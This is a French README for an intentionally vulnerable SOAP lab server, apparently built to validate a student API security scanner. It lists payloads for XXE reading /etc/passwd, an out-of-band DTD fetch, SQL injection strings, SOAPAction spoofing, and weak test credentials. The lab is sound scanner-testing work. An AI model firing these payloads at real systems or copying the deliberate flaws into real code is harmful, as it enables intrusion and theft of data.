# APISec Lab — Vulnerable SOAP Server

> ⚠️ **AVERTISSEMENT DE SÉCURITÉ**  
> Ce serveur est **intentionnellement vulnérable**. Il est destiné exclusivement aux tests de sécurité dans un environnement isolé. **Ne jamais déployer en production ni exposer sur Internet.**

---

## Vue d'ensemble

Serveur SOAP Python conçu pour valider le scanner SOAP du projet **APISec PFE**.  
Il expose des vulnérabilités réelles et documentées, couvrant les 12 tests du scanner.

**Stack technique :**
- Python 3.11 + Flask 3 (serveur HTTP)
- lxml (parsing XML **sans protection XXE**)
- SQLite in-memory (SQLi réelle)
- Docker + docker-compose

---

## Démarrage rapide

```bash
# Cloner / se placer dans le répertoire
cd vulnerable-soap-server

# Build et démarrage
docker-compose up --build -d

# Vérifier que le serveur tourne
curl http://localhost:8080/health

# Récupérer le WSDL (SOAP-001)
curl http://localhost:8080/?wsdl
```

---

## Endpoints

| Endpoint            | Service      | Description                        |
|---------------------|--------------|------------------------------------|
| `GET /?wsdl`        | —            | WSDL public sans auth (SOAP-001)   |
| `POST /soap/user`   | UserService  | GetUser, GetAllUsers, SearchUsers  |
| `POST /soap/auth`   | AuthService  | Login, ValidateToken               |
| `POST /soap/data`   | DataService  | ProcessXML, GetOrder               |
| `POST /soap/admin`  | AdminService | GetSecrets                         |
| `GET  /health`      | —            | Health check JSON                  |

---

## Vulnérabilités couvertes

### SOAP-001 — WSDL accessible sans authentification
**Localisation :** `app.py` → route `serve_wsdl()`  
**Test :**
```bash
curl http://localhost:8080/?wsdl
```
Le WSDL est servi sans aucun contrôle d'accès.

---

### SOAP-002 — Énumération de services via WSDL
**Localisation :** `app.py` → constante `WSDL`  
Le WSDL liste explicitement `AdminService`, `UserService`, `AuthService`, `DataService` avec toutes leurs opérations internes.

---

### SOAP-003 — XXE Injection via le corps SOAP
**Localisation :** `app.py` → `parse_soap_body()` et `op_process_xml()`  
**Payload :**
```xml
<ProcessXMLRequest>
  <xmlData><![CDATA[
    <?xml version="1.0"?>
    <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
    <root>&xxe;</root>
  ]]></xmlData>
</ProcessXMLRequest>
```
lxml est configuré avec `resolve_entities=True` (défaut vulnérable).

---

### SOAP-004 — Blind XXE out-of-band
**Localisation :** `app.py` → `parse_soap_body()` (`no_network=False`)  
Le serveur OOB tourne sur le port **9090** dans docker-compose.  
**Payload :**
```xml
<!DOCTYPE foo [
  <!ENTITY % dtd SYSTEM "http://oob-listener:9090/evil.dtd">
  %dtd;
]>
```

---

### SOAP-005 — SQL Injection
**Localisation :** `app.py` → `op_get_user()`, `op_search_users()`, `op_login()`, `op_get_order()`  
Concaténation directe sans paramétrage :
```python
query = f"SELECT ... WHERE username = '{username}'"
```
**Payload SQLi classique :**
```
username = ' OR '1'='1
username = admin'--
```

---

### SOAP-006 — XML Injection dans le corps SOAP
**Localisation :** `app.py` → `op_search_users()`, `op_process_xml()`  
Les résultats sont injectés dans le XML de réponse sans échappement, permettant d'injecter des balises XML supplémentaires.

---

### SOAP-007 — Parameter Tampering
**Localisation :** `app.py` → `op_get_all_users()`, `op_get_order()`, `op_get_secrets()`  
Paramètres contrôlables par le client :
- `adminKey` dans `GetAllUsers` → jamais vérifié
- `role=admin` dans `GetOrder` → révèle des données cachées
- `discount` → accepté sans validation de plage
- `adminToken` dans `GetSecrets` → jamais vérifié

---

### SOAP-008 — WS-Security header absent
**Localisation :** `app.py` → `build_soap_response()`  
Aucune réponse n'inclut de header WS-Security. Aucune opération n'exige de WS-Security en entrée.

---

### SOAP-009 — Credentials en clair dans WS-Security UsernameToken
**Localisation :** `app.py` → `op_login()`, `extract_ws_security()`  
**Payload avec WS-Security PasswordText :**
```xml
<soap:Header>
  <wsse:Security>
    <wsse:UsernameToken>
      <wsse:Username>admin</wsse:Username>
      <wsse:Password Type="...PasswordText">admin123</wsse:Password>
    </wsse:UsernameToken>
  </wsse:Security>
</soap:Header>
```
Le serveur accepte et logue les credentials en clair.

---

### SOAP-010 — Replay attack (Timestamp/Nonce absents)
**Localisation :** `app.py` → `extract_ws_security()`  
Le Timestamp et le Nonce sont extraits mais **jamais vérifiés** :
```python
result["timestamp"] = el.text   # stocké mais JAMAIS vérifié
result["nonce"] = el.text       # stocké mais JAMAIS vérifié
```

---

### SOAP-011 — Message replay accepté après expiration
**Localisation :** `app.py` → `op_validate_token()`  
Les tokens sont valides indéfiniment. Un token capturé peut être rejoué à n'importe quel moment.

---

### SOAP-012 — SOAPAction header spoofing
**Localisation :** `app.py` → `dispatch()`  
Le routage se fait sur le corps SOAP. La divergence entre `SOAPAction` header et l'opération dans le body est **loguée mais non bloquée** :
```python
logger.warning(f"[SOAP-012] Header={header_action_short!r} vs Body={body_action!r} — MISMATCH accepted!")
```
**Test :**
```bash
# SOAPAction dit "GetUser" mais le body contient "Login"
curl -H 'SOAPAction: "http://apisec.lab/soap/GetUser"' \
     -d '<...body avec Login...>' \
     http://localhost:8080/soap/auth
```

---

## Exemples de requêtes SOAP

### GetUser (normal)
```bash
curl -s -X POST http://localhost:8080/soap/user \
  -H 'Content-Type: text/xml' \
  -H 'SOAPAction: "http://apisec.lab/soap/GetUser"' \
  -d '<?xml version="1.0"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:tns="http://apisec.lab/soap">
  <soap:Body>
    <tns:GetUserRequest>
      <username>alice</username>
    </tns:GetUserRequest>
  </soap:Body>
</soap:Envelope>'
```

### Login (SOAP-009 — credentials en clair)
```bash
curl -s -X POST http://localhost:8080/soap/auth \
  -H 'Content-Type: text/xml' \
  -H 'SOAPAction: "http://apisec.lab/soap/Login"' \
  -d '<?xml version="1.0"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"
               xmlns:tns="http://apisec.lab/soap"
               xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
  <soap:Header>
    <wsse:Security>
      <wsse:UsernameToken>
        <wsse:Username>admin</wsse:Username>
        <wsse:Password>admin123</wsse:Password>
      </wsse:UsernameToken>
    </wsse:Security>
  </soap:Header>
  <soap:Body>
    <tns:LoginRequest>
      <username>admin</username>
      <password>admin123</password>
    </tns:LoginRequest>
  </soap:Body>
</soap:Envelope>'
```

### SQLi dans GetUser
```bash
curl -s -X POST http://localhost:8080/soap/user \
  -H 'Content-Type: text/xml' \
  -H 'SOAPAction: "http://apisec.lab/soap/GetUser"' \
  -d '<?xml version="1.0"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:tns="http://apisec.lab/soap">
  <soap:Body>
    <tns:GetUserRequest>
      <username>'"'"' OR '"'"'1'"'"'='"'"'1'"'"'--</username>
    </tns:GetUserRequest>
  </soap:Body>
</soap:Envelope>'
```

---

## Architecture

```
vulnerable-soap-server/
├── app.py              ← Serveur SOAP principal (Flask + lxml)
├── Dockerfile          ← Image Python 3.11-slim
├── docker-compose.yml  ← Serveur SOAP + listener OOB (port 9090)
├── requirements.txt    ← Flask, lxml
└── README.md           ← Ce fichier
```

---

## Données de test

**Utilisateurs SQLite :**
| username | password    | role  |
|----------|-------------|-------|
| admin    | admin123    | admin |
| alice    | password    | user  |
| bob      | b0bSecure!  | user  |
| service  | svc_p@ss    | svc   |

**Secrets en base :**
- `db_password`, `api_key`, `jwt_secret`

---

## Arrêt

```bash
docker-compose down
```

---

*Projet APISec — PFE Sécurité API*
